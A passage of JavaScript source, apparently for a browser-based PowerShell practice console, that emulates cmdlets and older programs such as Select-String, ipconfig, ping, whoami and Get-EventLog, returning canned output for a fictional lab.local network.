  def('ConvertFrom-Csv', 'Turns CSV text into objects. -Delimiter and -Header read other layouts, like IIS logs.', function (b, input) { var co = csvOpts(b); var src = input ? flat(input) : toArr(b.get('InputObject', 0) || []); return parseCsvLines(src.map(toStr).join('\n').split('\n'), co.delim, co.header); });
  def('ConvertTo-Html', 'Turns objects into HTML text.', function (b, input) {
    needInput(input, 'ConvertTo-Html');
    var props = selectProps(this, b, 0); props = props ? props.map(function (p) { return typeof p === 'object' ? p.label : p; }) : (isObj(input[0]) ? (input[0].__selected || propKeys(input[0])) : ['*']);
    var title = toStr(b.get('Title') || 'HTML TABLE');
    var lines = ['<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Strict//EN"  "http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd">', '<html xmlns="http://www.w3.org/1999/xhtml">', '<head>', '<title>' + title + '</title>', '</head><body>'];
    if (b.has('PreContent')) lines.push(toStr(b.get('PreContent')));
    lines.push('<table>', '<colgroup>' + props.map(function () { return '<col/>'; }).join('') + '</colgroup>', '<tr>' + props.map(function (p) { return '<th>' + p + '</th>'; }).join('') + '</tr>');
    input.forEach(function (o) { lines.push('<tr>' + props.map(function (p) { return '<td>' + cellStr(getProp(o, p)) + '</td>'; }).join('') + '</tr>'); });
    lines.push('</table>', '</body></html>');
    return lines;
  });
  def('Compare-Object', 'Compares two sets of objects and shows the differences.', function (b) {
    var ref = flat(toArr(b.get('ReferenceObject', 0))), dif = flat(toArr(b.get('DifferenceObject', 1))), props = b.has('Property') ? toArr(b.get('Property')).map(toStr) : null;
    var key = function (o) { return props ? props.map(function (p) { return toStr(getProp(o, p)).toLowerCase(); }).join('|') : toStr(o).toLowerCase(); };
    var out = [], rk = ref.map(key), dk = dif.map(key);
    var mk = function (o, ind) { var r = { __type: 'PSCustomObject' }; if (props) props.forEach(function (p) { r[p] = getProp(o, p); }); else r.InputObject = o; r.SideIndicator = ind; return r; };
    // Each item on one side can match only one item on the other, like real Compare-Object.
    var usedR = rk.map(function () { return false; }), usedD = dk.map(function () { return false; });
    dk.forEach(function (k, i) { for (var j = 0; j < rk.length; j++) if (!usedR[j] && rk[j] === k) { usedR[j] = true; usedD[i] = true; break; } });
    dif.forEach(function (o, i) { if (!usedD[i]) out.push(mk(o, '=>')); });
    ref.forEach(function (o, i) { if (!usedR[i]) out.push(mk(o, '<=')); });
    if (b.sw('IncludeEqual')) dif.forEach(function (o, i) { if (usedD[i]) out.push(mk(o, '==')); });
    return out;
  });
  def('Select-String', 'Searches text and files for a pattern, like findstr or grep.', function (b, input) {
    var patV = b.get('Pattern', 0), pat = toStr(patV), self = this, out = [], re;
    var src = toArr(patV).map(function (pp) { pp = toStr(pp); return b.sw('SimpleMatch') ? pp.replace(/[.*+?^${}()|[\]\\]/g, '\\$&') : pp; }).join('|'), flags = b.sw('CaseSensitive') ? '' : 'i';
    try { re = new RegExp(src, flags); } catch (e) { throw new PSError('That pattern is not a valid regular expression: ' + pat); }
    function matchesOf(line) {
      var m = new RegExp(src, flags).exec(line);
      if (!m) return [];
      return [{ __type: 'PSCustomObject', Value: m[0], Index: m.index, Length: m[0].length, Groups: m.map(function (g, gi) { return { __type: 'PSCustomObject', Value: g === undefined ? '' : g, Name: String(gi), Success: g !== undefined }; }) }];
    }
    function searchNode(n) {
      if (n.type !== 'file') return;
      (n.content || '').replace(/\r\n/g, '\n').split('\n').forEach(function (line, i) {
        if (re.test(line)) out.push({ __type: 'MatchInfo', Path: n.path, LineNumber: i + 1, Line: line, Filename: self.leafOf(n.path), Pattern: pat, Matches: matchesOf(line), __line: n.path + ':' + (i + 1) + ':' + line });
      });
    }
    var paths = b.has('Path') ? toArr(b.get('Path')) : (b.pos.length > 1 ? toArr(b.get('x', 1)) : null);
    if (paths) {
      paths.forEach(function (p) { self.globNodes(p).forEach(searchNode); });
      return out;
    }
    (input || []).forEach(function (s0) {
      if (s0 && (s0.__type === 'FileInfo') && s0.FullName) { var nd = self.node(s0.FullName); if (nd) { searchNode(nd); return; } }
      var t = toStr(s0); if (re.test(t)) out.push({ __type: 'MatchInfo', Line: t, LineNumber: 1, Pattern: pat, Matches: matchesOf(t), __line: t });
    });
    return out;
  });
  def('Tee-Object', 'Saves output to a file or variable and also passes it on.', function (b, input) {
    if (b.has('Variable')) this.setVar(toStr(b.get('Variable')), unwrap(input || []));
    if (b.has('FilePath')) this.writeFile(b.get('FilePath'), formatValues(this, input || []).map(function (l) { return l.text; }).join('\r\n'), false);
    return input;
  });
  def('Get-Random', 'Gets a random number, or random items from a list.', function (b, input) {
    if (input && input.length) return input[Math.floor(Math.random() * input.length)];
    var max = b.has('Maximum') ? Number(b.get('Maximum')) : 2147483647, min = b.has('Minimum') ? Number(b.get('Minimum')) : 0;
    return Math.floor(Math.random() * (max - min)) + min;
  });
  def('New-Object', 'Creates an object.', function (b) {
    var t = toStr(b.get('TypeName', 0)).toLowerCase();
    if (/psobject|pscustomobject/.test(t)) { var props = b.get('Property'); return this.cast('pscustomobject', props || newHash()); }
    if (/windowsprincipal/.test(t)) return { __type: 'Principal', Identity: b.get('ArgumentList', 1) };
    throw new PSError('New-Object for ' + t + ' is not available in the practice console.', 'unsupported');
  });


  // ======================================================================
  //  Everyday commands a beginner tries (added after the first round of testing)
  // ======================================================================
  LIST_TYPES.Host = ['Name', 'Version', 'InstanceId', 'UI', 'CurrentCulture', 'CurrentUICulture', 'PrivateData', 'DebuggerEnabled', 'IsRunspacePushed', 'Runspace'];
  LIST_TYPES.TimeZoneInfo = ['Id', 'DisplayName', 'StandardName', 'DaylightName', 'BaseUtcOffset', 'SupportsDaylightSavingTime'];
  LIST_TYPES.OSVersion = ['Platform', 'ServicePack', 'Version', 'VersionString'];
  DEFAULT_PROPS.HistoryInfo = ['Id', 'CommandLine'];
  DEFAULT_PROPS.Culture = ['LCID', 'Name', 'DisplayName'];
  DEFAULT_PROPS.PSModuleInfo = ['ModuleType', 'Version', 'Name', 'ExportedCommands'];
  DEFAULT_PROPS.HotFix = ['Source', 'Description', 'HotFixID', 'InstalledBy', 'InstalledOn'];
  DEFAULT_PROPS.LocalUser = ['Name', 'Enabled', 'Description'];
  DEFAULT_PROPS.LocalGroup = ['Name', 'Description'];
  DEFAULT_PROPS.LocalPrincipal = ['ObjectClass', 'Name', 'PrincipalSource'];
  DEFAULT_PROPS.Volume = ['DriveLetter', 'FriendlyName', 'FileSystemType', 'DriveType', 'HealthStatus', 'OperationalStatus', 'SizeRemaining', 'Size'];
  DEFAULT_PROPS.PhysicalDisk = ['Number', 'Friendly Name', 'Serial Number', 'HealthStatus', 'OperationalStatus', 'Total Size', 'Partition Style'];
  DEFAULT_PROPS.EventLogEntry = ['Index', 'Time', 'EntryType', 'Source', 'InstanceID', 'Message'];
  DEFAULT_PROPS.EventRecord = ['TimeCreated', 'Id', 'LevelDisplayName', 'Message'];
  DEFAULT_PROPS.PathInfo = ['Path'];
  DEFAULT_PROPS.DnsRecord = ['Name', 'Type', 'TTL', 'Section', 'IPAddress'];

  var IPS = { 'lab-web01': '10.10.20.21', 'lab-web02': '10.10.20.22', 'lab-sql01': '10.10.20.31', 'localhost': '127.0.0.1', '.': '127.0.0.1' };
  function ipOf(name) { var n = String(name).toLowerCase().replace(/\.lab\.local$/, ''); if (IPS[n]) return IPS[n]; for (var k in IPS) if (IPS[k] === n && k !== 'localhost' && k !== '.') return n; return null; }
  function guid() { var h = '0123456789abcdef', s = ''; for (var i = 0; i < 32; i++) s += h[Math.floor(Math.random() * 16)]; return s.substr(0, 8) + '-' + s.substr(8, 4) + '-4' + s.substr(13, 3) + '-a' + s.substr(17, 3) + '-' + s.substr(20, 12); }

  function appArgs(session, b) {
    var out = [];
    b.raw.forEach(function (a) {
      if (a.name !== null) { out.push('-' + a.name); if (a.value !== null && a.value !== undefined && a.value !== true) { var v = session.evalExpr(a.value); if (v !== true) out.push(toStr(v)); } }
      else out.push(toStr(session.evalExpr(a.value)));
    });
    return out;
  }
  Session.prototype.hostObj = function () {
    if (!this._host) this._host = { __type: 'Host', Name: 'Windows PowerShell ISE Host', Version: { __type: 'Version', Major: 5, Minor: 1, Build: 20348, Revision: 2849 },
      InstanceId: guid(), UI: 'System.Management.Automation.Internal.Host.InternalHostUserInterface', CurrentCulture: 'en-US', CurrentUICulture: 'en-US',
      PrivateData: 'Microsoft.PowerShell.Host.ISE.ISEOptions', DebuggerEnabled: true, IsRunspacePushed: false, Runspace: 'System.Management.Automation.Runspaces.LocalRunspace' };
    return this._host;
  };
  def('Get-Host', 'Shows the program hosting PowerShell, including its version.', function () { return this.hostObj(); });

  // ---- history ----
  def('Get-History', 'Lists the commands run in this window.', function (b) {
    var h = this.history || [], n = b.has('Count') ? Number(b.get('Count')) : (b.pos.length ? null : h.length);
    if (b.pos.length) { var id = Number(b.get('Id', 0)); return h.filter(function (x) { return x.Id === id; }); }
    return h.slice(Math.max(0, h.length - n));
  });
  def('Clear-History', 'Clears the list of commands run in this window.', function () { this.history = []; this.clearedHistory = true; return []; });
  def('Invoke-History', 'Runs a command from the history again.', function (b) {
    var h = this.history || [];
    if (!h.length) throw new PSError('Invoke-History : Cannot locate the history for command line (no commands have been run yet).');
    var id = b.pos.length || b.has('Id') ? Number(b.get('Id', 0)) : h[h.length - 1].Id;
    var e = h.filter(function (x) { return x.Id === id; })[0];
    if (!e) throw new PSError('Invoke-History : Cannot locate history for Id ' + id + '.');
    this.emitText(e.CommandLine, 'out');
    return this.runSub(e.CommandLine);
  });

  // ---- culture, time zone, computer info ----
  def('Get-Culture', 'Shows the language and number/date format settings.', function () { return { __type: 'Culture', LCID: 1033, Name: 'en-US', DisplayName: 'English (United States)' }; });
  def('Get-UICulture', 'Shows the display language.', function () { return { __type: 'Culture', LCID: 1033, Name: 'en-US', DisplayName: 'English (United States)' }; });
  def('Get-TimeZone', 'Shows the time zone.', function (b) {
    var tz = function (id, dn, off, dst) { return { __type: 'TimeZoneInfo', Id: id, DisplayName: dn, StandardName: id, DaylightName: id.replace('Standard', 'Daylight'), BaseUtcOffset: off, SupportsDaylightSavingTime: dst }; };
    if (b.sw('ListAvailable')) return [tz('Pacific Standard Time', '(UTC-08:00) Pacific Time (US & Canada)', '-08:00:00', true), tz('Mountain Standard Time', '(UTC-07:00) Mountain Time (US & Canada)', '-07:00:00', true),
      tz('Central Standard Time', '(UTC-06:00) Central Time (US & Canada)', '-06:00:00', true), tz('Eastern Standard Time', '(UTC-05:00) Eastern Time (US & Canada)', '-05:00:00', true), tz('UTC', '(UTC) Coordinated Universal Time', '00:00:00', false)];
    return tz('Eastern Standard Time', '(UTC-05:00) Eastern Time (US & Canada)', '-05:00:00', true);
  });
  def('Get-ComputerInfo', 'Shows a long list of facts about the computer and Windows.', function (b) {
    var os = COMMANDS['get-ciminstance'].impl.call(this, { get: function (n, i) { return n === 'ClassName' || i === 0 ? 'Win32_OperatingSystem' : undefined; } });
    var info = { __type: 'PSCustomObject', WindowsBuildLabEx: '20348.1.amd64fre.fe_release.210507-1500', WindowsCurrentVersion: '6.3', WindowsEditionId: 'ServerStandard',
      WindowsInstallationType: 'Server', WindowsProductName: 'Windows Server 2022 Standard', WindowsVersion: '2009', BiosManufacturer: 'Microsoft Corporation',
      CsDomain: 'lab.local', CsManufacturer: 'Microsoft Corporation', CsModel: 'Virtual Machine', CsName: COMPUTER, CsNumberOfLogicalProcessors: 2, CsTotalPhysicalMemory: 8589463552,
      OsName: 'Microsoft Windows Server 2022 Standard', OsVersion: '10.0.20348', OsBuildNumber: '20348', OsArchitecture: '64-bit', OsLastBootUpTime: os.LastBootUpTime,
      OsUptime: makeTimeSpan(new Date() - os.LastBootUpTime), OsLanguage: 'en-US', TimeZone: '(UTC-05:00) Eastern Time (US & Canada)', LogonServer: '\\\\LAB-DC01', PowerPlatformRole: 'Desktop' };
    var want = b.get('Property', 0);
    if (want !== undefined) {
      var res = toArr(want).map(wildToRe), sel = { __type: 'PSCustomObject' };
      Object.keys(info).forEach(function (k) { if (k !== '__type' && res.some(function (r) { return r.test(k); })) sel[k] = info[k]; });
      return sel;
    }
    return info;
  });

  // ---- who and where am I ----
  def('whoami', 'Shows the account you are signed in as (an older program, not a cmdlet).', function (b) {
    var flags = appArgs(this, b).join(' ').toLowerCase(), args = flags;
    var who = 'lab\\' + this.user.toLowerCase();
    if (/groups/.test(flags) || /groups/.test(args)) return ['', 'GROUP INFORMATION', '-----------------', '', 'Group Name                             Type             Attributes',
      '====================================== ================ ==================================================', 'Everyone                               Well-known group Mandatory group, Enabled by default, Enabled group',
      'BUILTIN\\Users                          Alias            Mandatory group, Enabled by default, Enabled group', 'BUILTIN\\Remote Management Users        Alias            Mandatory group, Enabled by default, Enabled group',
      'LAB\\Lab Admins                         Group            Mandatory group, Enabled by default, Enabled group', ''];
    return who;
  }, { app: true });

  // ---- network ----
  def('ipconfig', 'Shows the IP addresses (an older program; its output is text, not objects).', function (b) {
    var all = appArgs(this, b).some(function (a) { return /^[\/-]all$/i.test(a); });
    var lines = ['', 'Windows IP Configuration', ''];
    if (all) lines = lines.concat(['   Host Name . . . . . . . . . . . . : ' + COMPUTER, '   Primary Dns Suffix  . . . . . . . : lab.local', '   Node Type . . . . . . . . . . . . : Hybrid', '   IP Routing Enabled. . . . . . . . : No', '']);
    lines = lines.concat(['', 'Ethernet adapter Ethernet:', '', '   Connection-specific DNS Suffix  . : lab.local']);
    if (all) lines = lines.concat(['   Description . . . . . . . . . . . : Microsoft Hyper-V Network Adapter', '   Physical Address. . . . . . . . . : 00-15-5D-01-0A-15', '   DHCP Enabled. . . . . . . . . . . : No']);
    lines = lines.concat(['   Link-local IPv6 Address . . . . . : fe80::4c2a:1b3f:9d2e:7a10%6', '   IPv4 Address. . . . . . . . . . . : 10.10.20.21', '   Subnet Mask . . . . . . . . . . . : 255.255.255.0', '   Default Gateway . . . . . . . . . : 10.10.20.1']);
    if (all) lines = lines.concat(['   DNS Servers . . . . . . . . . . . : 10.10.20.10', '                                       10.10.20.11']);
    return lines;
  }, { app: true });
  def('Get-NetIPAddress', 'Lists the IP addresses on this computer, as objects.', function (b) {
    var fam = b.has('AddressFamily') ? toStr(b.get('AddressFamily')).toLowerCase() : '';
    var mk = function (ip, idx, alias, f, pl, origin) { return { __type: 'PSCustomObject', IPAddress: ip, InterfaceIndex: idx, InterfaceAlias: alias, AddressFamily: f, Type: 'Unicast', PrefixLength: pl, PrefixOrigin: origin, SuffixOrigin: origin, AddressState: 'Preferred', ValidLifetime: 'Infinite ([TimeSpan]::MaxValue)', PreferredLifetime: 'Infinite ([TimeSpan]::MaxValue)', SkipAsSource: false, PolicyStore: 'ActiveStore' }; };
    var list = [mk('fe80::4c2a:1b3f:9d2e:7a10%6', 6, 'Ethernet', 'IPv6', 64, 'WellKnown'), mk('::1', 1, 'Loopback Pseudo-Interface 1', 'IPv6', 128, 'WellKnown'),
      mk('10.10.20.21', 6, 'Ethernet', 'IPv4', 24, 'Manual'), mk('127.0.0.1', 1, 'Loopback Pseudo-Interface 1', 'IPv4', 8, 'WellKnown')];
    if (fam) list = list.filter(function (x) { return x.AddressFamily.toLowerCase() === fam; });
    return list;
  });
  def('Test-NetConnection', 'Checks whether a computer answers, and optionally whether a port is open.', function (b) {
    var name = toStr(b.get('ComputerName', 0) || 'internetbeacon.msedge.net'), port = b.has('Port') ? Number(b.get('Port')) : (b.has('CommonTCPPort') ? ({ http: 80, rdp: 3389, smb: 445, winrm: 5985 })[toStr(b.get('CommonTCPPort')).toLowerCase()] : null);
    var ip = ipOf(name), quiet = b.has('InformationLevel') && /quiet/i.test(toStr(b.get('InformationLevel')));
    var open = ip !== null && (port === null || [80, 443, 3389, 445, 5985, 1433].indexOf(port) >= 0 && !(port === 1433 && !/sql/i.test(name) && ip !== '10.10.20.31'));
    if (quiet) return port === null ? ip !== null : open;
    if (!ip) { this.warn('Name resolution of ' + name + ' failed'); return { __type: 'PSCustomObject', ComputerName: name, RemoteAddress: '', InterfaceAlias: '', SourceAddress: '', PingSucceeded: false }; }
    if (port !== null) {
      if (!open) this.warn('TCP connect to (' + ip + ' : ' + port + ') failed');
      return { __type: 'PSCustomObject', ComputerName: name, RemoteAddress: ip, RemotePort: port, InterfaceAlias: 'Ethernet', SourceAddress: '10.10.20.21', TcpTestSucceeded: open };
    }
    return { __type: 'PSCustomObject', ComputerName: name, RemoteAddress: ip, InterfaceAlias: 'Ethernet', SourceAddress: '10.10.20.21', PingSucceeded: true, PingReplyDetails: '(RTT) : 0 ms' };
  });
  def('ping', 'Sends test packets to a computer (an older program; its output is text).', function (b) {
    var args = appArgs(this, b);
    var host = args.filter(function (a) { return a.charAt(0) !== '-' && !/^\d+$/.test(a); })[0];
    var ni = args.indexOf('-n'), n = ni >= 0 ? Number(args[ni + 1]) || 4 : 4;
    if (!host) return ['', 'Usage: ping [-n count] target_name'];
    var ip = ipOf(host);
    if (!ip) { this.lastExit = 1; return ['Ping request could not find host ' + host + '. Please check the name and try again.']; }
    var lines = ['', 'Pinging ' + (ip === '127.0.0.1' ? host : host.toUpperCase() + '.lab.local') + ' [' + ip + '] with 32 bytes of data:'];
    for (var i = 0; i < n; i++) lines.push('Reply from ' + ip + ': bytes=32 time<1ms TTL=128');
    lines = lines.concat(['', 'Ping statistics for ' + ip + ':', '    Packets: Sent = ' + n + ', Received = ' + n + ', Lost = 0 (0% loss),', 'Approximate round trip times in milli-seconds:', '    Minimum = 0ms, Maximum = 1ms, Average = 0ms']);
    this.lastExit = 0;
    return lines;
  }, { app: true });
  def('Resolve-DnsName', 'Looks up a name in DNS and returns its IP address.', function (b) {
    var name = toStr(b.get('Name', 0)), ip = ipOf(name);
    if (!ip) { this.nonTerm('Resolve-DnsName : ' + name + ' : DNS name does not exist', { target: name }); return []; }
    return { __type: 'DnsRecord', Name: name.toUpperCase().replace(/(\.LAB\.LOCAL)?$/, '.lab.local').replace('.LAB.LOCAL', '.lab.local'), Type: 'A', TTL: 1200, Section: 'Answer', IPAddress: ip };
  });
  def('nslookup', 'Looks up a name in DNS (an older program; its output is text).', function (b) {
    var name = b.pos.length ? toStr(this.evalExpr(b.pos[0])) : '', ip = ipOf(name);
    var head = ['Server:  lab-dc01.lab.local', 'Address:  10.10.20.10', ''];
    if (!ip) return head.concat(['*** lab-dc01.lab.local can\'t find ' + name + ': Non-existent domain']);
    return head.concat(['Name:    ' + name.toLowerCase().replace(/(\.lab\.local)?$/, '.lab.local'), 'Address:  ' + ip]);
  }, { app: true });

  // ---- modules ----
  Session.prototype.modules = function () {
    if (!this._modules) this._modules = [['Manifest', '3.1.0.0', 'Microsoft.PowerShell.Management', '{Add-Computer, Add-Content, Checkpoint-Computer, Clear-Content...}'],
      ['Manifest', '3.1.0.0', 'Microsoft.PowerShell.Utility', '{Add-Member, Add-Type, Clear-Variable, Compare-Object...}'], ['Script', '1.0.0.0', 'ISE', '{Get-IseSnippet, Import-IseSnippet, New-IseSnippet}']];
    return this._modules;
  };
  var AVAILABLE_MODULES = [['Manifest', '1.0.0.0', 'CimCmdlets'], ['Manifest', '2.0.0.0', 'DnsClient'], ['Manifest', '1.1.0.0', 'IISAdministration'], ['Manifest', '1.0.0.0', 'Microsoft.PowerShell.LocalAccounts'],
    ['Manifest', '3.1.0.0', 'Microsoft.PowerShell.Management'], ['Manifest', '3.0.0.0', 'Microsoft.PowerShell.Security'], ['Manifest', '3.1.0.0', 'Microsoft.PowerShell.Utility'],
    ['Manifest', '1.0.0.0', 'NetTCPIP'], ['Manifest', '1.0.0.0', 'PKI'], ['Script', '2.0.0', 'PSReadline'], ['Manifest', '2.0.0.0', 'ServerManager'], ['Manifest', '2.0.0.0', 'Storage'], ['Manifest', '1.0.0.0', 'WebAdministration']];
  def('Get-Module', 'Lists the modules (packages of commands) that are loaded, or with -ListAvailable, installed.', function (b) {
    var src = b.sw('ListAvailable') ? AVAILABLE_MODULES.map(function (m) { return [m[0], m[1], m[2], '']; }) : this.modules();
    var list = src.map(function (m) { return { __type: 'PSModuleInfo', ModuleType: m[0], Version: m[1], Name: m[2], ExportedCommands: m[3] }; });
    var name = b.get('Name', 0);
    if (name !== undefined) { var r = toArr(name).map(wildToRe); list = list.filter(function (m) { return r.some(function (x) { return x.test(m.Name); }); }); }
    if (b.sw('ListAvailable') && list.length) return [{ __formatted: true, lines: ['', '', '    Directory: C:\\Windows\\system32\\WindowsPowerShell\\v1.0\\Modules', ''] }].concat(list);
    return list;
  });
  def('Import-Module', 'Loads a module so its commands can be used.', function (b) {
    var name = toStr(b.get('Name', 0)), m = AVAILABLE_MODULES.filter(function (x) { return x[2].toLowerCase() === name.toLowerCase(); })[0];
    if (!m) throw new PSError("Import-Module : The specified module '" + name + "' was not loaded because no valid module file was found in any module directory.");
    var mods = this.modules();
    if (!mods.some(function (x) { return x[2] === m[2]; })) mods.push([m[0], m[1], m[2], '{...}']);
    return [];
  });

  // ---- updates, users, groups ----
  def('Get-HotFix', 'Lists the Windows updates installed.', function () {
    var self = this;
    return [['Update', 'KB5011497', 120], ['Security Update', 'KB5031364', 45], ['Security Update', 'KB5032198', 30], ['Update', 'KB5034439', 12]].map(function (h) {
      var d = daysAgo(h[2], 3); d.setHours(0, 0, 0, 0);
      return { __type: 'HotFix', Source: COMPUTER, Description: h[0], HotFixID: h[1], InstalledBy: 'NT AUTHORITY\\SYSTEM', InstalledOn: d };
    });
  });
  def('Get-LocalUser', 'Lists the local user accounts on this computer.', function (b) {
    var list = [['Administrator', false, 'Built-in account for administering the computer/domain'], ['DefaultAccount', false, 'A user account managed by the system.'],
      ['Guest', false, 'Built-in account for guest access to the computer/domain'], ['WDAGUtilityAccount', false, 'A user account managed and used by the system for Windows Defender Application Guard scenarios.']]
      .map(function (u) { return { __type: 'LocalUser', Name: u[0], Enabled: u[1], Description: u[2] }; });
    var name = b.get('Name', 0);
    if (name !== undefined) { var r = wildToRe(name); list = list.filter(function (u) { return r.test(u.Name); }); if (!list.length) this.nonTerm('Get-LocalUser : User ' + toStr(name) + ' was not found.'); }
    return list;
  });
  def('Get-LocalGroup', 'Lists the local groups on this computer.', function (b) {
    var list = [['Administrators', 'Administrators have complete and unrestricted access to the computer/domain'], ['Backup Operators', 'Backup Operators can override security restrictions for the sole purpose of backing up or restoring files'],
      ['Event Log Readers', 'Members of this group can read event logs from local machine'], ['IIS_IUSRS', 'Built-in group used by Internet Information Services.'],
      ['Remote Desktop Users', 'Members in this group are granted the right to logon remotely'], ['Remote Management Users', 'Members of this group can access WMI resources over management protocols (such as WS-Management via the Windows Remote Management service).'],
      ['Users', 'Users are prevented from making accidental or intentional system-wide changes and can run most applications']].map(function (g) { return { __type: 'LocalGroup', Name: g[0], Description: g[1] }; });
    var name = b.get('Name', 0);
    if (name !== undefined) { var r = wildToRe(name); list = list.filter(function (g) { return r.test(g.Name); }); }
    return list;
  });
  def('Get-LocalGroupMember', 'Lists who is in a local group, such as Administrators.', function (b) {
    var g = toStr(b.get('Group', 0) || b.get('Name')).toLowerCase();
    var members = { administrators: [['User', COMPUTER + '\\Administrator', 'Local'], ['Group', 'LAB\\Domain Admins', 'ActiveDirectory'], ['Group', 'LAB\\Lab Admins', 'ActiveDirectory']],
      'remote management users': [['Group', 'LAB\\Lab Admins', 'ActiveDirectory']], users: [['Group', 'NT AUTHORITY\\Authenticated Users', 'Unknown'], ['Group', 'NT AUTHORITY\\INTERACTIVE', 'Unknown']], 'iis_iusrs': [] };
    if (!members[g]) throw new PSError('Get-LocalGroupMember : Group ' + toStr(b.get('Group', 0) || b.get('Name')) + ' was not found.');
    return members[g].map(function (m) { return { __type: 'LocalPrincipal', ObjectClass: m[0], Name: m[1], PrincipalSource: m[2] }; });
  });

  // ---- storage ----
  def('Get-Volume', 'Lists the disk volumes (drive letters) with their free space.', function () {
    return [{ __type: 'Volume', DriveLetter: 'C', FriendlyName: '', FileSystemType: 'NTFS', DriveType: 'Fixed', HealthStatus: 'Healthy', OperationalStatus: 'OK', SizeRemaining: '41.69 GB', Size: '99.51 GB' },
      { __type: 'Volume', DriveLetter: '', FriendlyName: 'Recovery', FileSystemType: 'NTFS', DriveType: 'Fixed', HealthStatus: 'Healthy', OperationalStatus: 'OK', SizeRemaining: '87.52 MB', Size: '524 MB' }];
  });
  def('Get-Disk', 'Lists the physical disks.', function () {
    return [{ __type: 'PhysicalDisk', Number: 0, 'Friendly Name': 'Msft Virtual Disk', 'Serial Number': '', HealthStatus: 'Healthy', OperationalStatus: 'Online', 'Total Size': '100 GB', 'Partition Style': 'GPT' }];
  });

  // ---- event logs ----
  function sampleEvents(log) {
    var s = log === 'application'
      ? [['Information', 'MsiInstaller', 1033, 'Windows Installer installed the product. Product Name: Lab Monitoring Agent.'], ['Warning', 'ASP.NET 4.0.30319.0', 1309, 'Event code: 3005. An unhandled exception has occurred.'],
         ['Information', 'Windows Error Reporting', 1001, 'Fault bucket, type 0'], ['Error', 'Application Error', 1000, 'Faulting application name: w3wp.exe, version: 10.0.20348.1'], ['Information', 'SecurityCenter', 15, 'Updated Windows Defender status successfully to SECURITY_PRODUCT_STATE_ON.']]
      : [['Information', 'Service Control Manager', 7036, 'The Windows Update service entered the stopped state.'], ['Error', 'Service Control Manager', 7000, 'The Lab Monitoring Agent service failed to start due to the following error: The system cannot find the file specified.'],
         ['Information', 'EventLog', 6013, 'The system uptime is 345612 seconds.'], ['Warning', 'Microsoft-Windows-Time-Service', 134, 'NtpClient was unable to set a manual peer to use as a time source because of DNS resolution error.'],
         ['Information', 'Microsoft-Windows-Kernel-General', 16, 'The access history in hive was cleared updating 12 keys and creating 3 modified pages.'], ['Information', 'Service Control Manager', 7040, 'The start type of the Background Intelligent Transfer Service service was changed from auto start to demand start.'],
         ['Error', 'Microsoft-Windows-DistributedCOM', 10016, 'The application-specific permission settings do not grant Local Activation permission.'], ['Information', 'Microsoft-Windows-Kernel-Power', 109, 'The kernel power manager has initiated a shutdown transition.']];
    var t = new Date();
    return s.map(function (e, i) { var d = new Date(t.getTime() - (i * 97 + 13) * 60000); return { level: e[0], source: e[1], id: e[2], msg: e[3], time: d, index: 48210 - i }; });
  }
  def('Get-EventLog', 'Reads a classic event log, like System or Application (Windows PowerShell 5.1 only).', function (b) {
    var log = toStr(b.get('LogName', 0) || '').toLowerCase();
    if (b.sw('List')) return ['Application', 'Security', 'System', 'Windows PowerShell'].map(function (l) { return { __type: 'PSCustomObject', Log: l, 'Max(K)': 20480, Retain: 0, OverflowAction: 'OverwriteAsNeeded', Entries: l === 'Security' ? 32014 : 4120 }; });
    if (!log) throw new PSError('Get-EventLog needs a log name, like: Get-EventLog -LogName System -Newest 10');
    if (log === 'security') throw new PSError('Get-EventLog : Requested registry access is not allowed. (The Security log needs an elevated window.)');
    if (log !== 'system' && log !== 'application') throw new PSError("Get-EventLog : The event log '" + toStr(b.get('LogName', 0)) + "' on computer '.' does not exist.");
    var ev = sampleEvents(log);
    if (b.has('EntryType')) { var et = toArr(b.get('EntryType')).map(function (x) { return toStr(x).toLowerCase(); }); ev = ev.filter(function (e) { return et.indexOf(e.level.toLowerCase()) >= 0; }); }
    if (b.has('Source')) { var sr = wildToRe(b.get('Source')); ev = ev.filter(function (e) { return sr.test(e.source); }); }
    if (b.has('Newest')) ev = ev.slice(0, Number(b.get('Newest')));
    return ev.map(function (e) { return { __type: 'EventLogEntry', Index: e.index, Time: fmtDate(e.time, 'MMM dd HH:mm'), EntryType: e.level, Source: e.source, InstanceID: e.id, EventID: e.id, Message: e.msg, TimeGenerated: e.time }; });
  });
  def('Get-WinEvent', 'Reads event logs, newer and faster than Get-EventLog.', function (b) {
    var fh = b.get('FilterHashtable'), log, level = null;
    if (fh && fh.__hash) { log = toStr(fh.__data.logname || ''); if (fh.__data.level !== undefined) level = Number(fh.__data.level); }
    else log = toStr(b.get('LogName', 0) || '');
    if (b.has('ListLog')) return ['Application', 'Security', 'System', 'Windows PowerShell'].map(function (l) { return { __type: 'PSCustomObject', LogMode: 'Circular', MaximumSizeInBytes: 20971520, RecordCount: l === 'Security' ? 32014 : 4120, LogName: l }; });
    log = log.toLowerCase();
    if (log === 'security') throw new PSError('Get-WinEvent : Attempted to perform an unauthorized operation. (The Security log needs an elevated window.)');
    if (log !== 'system' && log !== 'application') throw new PSError('Get-WinEvent : There is not an event log on the localhost computer that matches "' + log + '".');
    var names = { 1: 'Critical', 2: 'Error', 3: 'Warning', 4: 'Information' };
    var ev = sampleEvents(log).map(function (e) { return { __type: 'EventRecord', TimeCreated: e.time, Id: e.id, LevelDisplayName: e.level, Level: ({ Error: 2, Warning: 3, Information: 4 })[e.level], ProviderName: e.source, Message: e.msg, LogName: log === 'system' ? 'System' : 'Application' }; });
    if (level !== null) ev = ev.filter(function (e) { return e.Level === level; });
    if (b.has('MaxEvents')) ev = ev.slice(0, Number(b.get('MaxEvents')));
    void names;
    if (!ev.length) throw new PSError('Get-WinEvent : No events were found that match the specified selection criteria.');
    return [{ __formatted: true, lines: ['', '', '   ProviderName: (several)', ''] }].concat(ev);
  });

  // ---- paths and locations ----
  def('Resolve-Path', 'Turns a relative path or wildcard into full paths, and errors if it does not exist.', function (b) {
    var self = this, out = [];
    toArr(b.get('Path', 0) || '.').forEach(function (p) {
      var ns = self.globNodes(p);
      if (!ns.length) { self.nonTerm("Resolve-Path : Cannot find path '" + self.resolvePath(p) + "' because it does not exist.", ctxFor(b)); return; }
      ns.forEach(function (n) { out.push({ __type: 'PathInfo', Path: n.path }); });
    });
    return out;
  });
  def('Push-Location', 'Remembers the current folder, then changes to a new one. Pop-Location goes back.', function (b) {
    this.locStack = this.locStack || [];
    var was = this.cwd;
    COMMANDS['set-location'].impl.call(this, b);
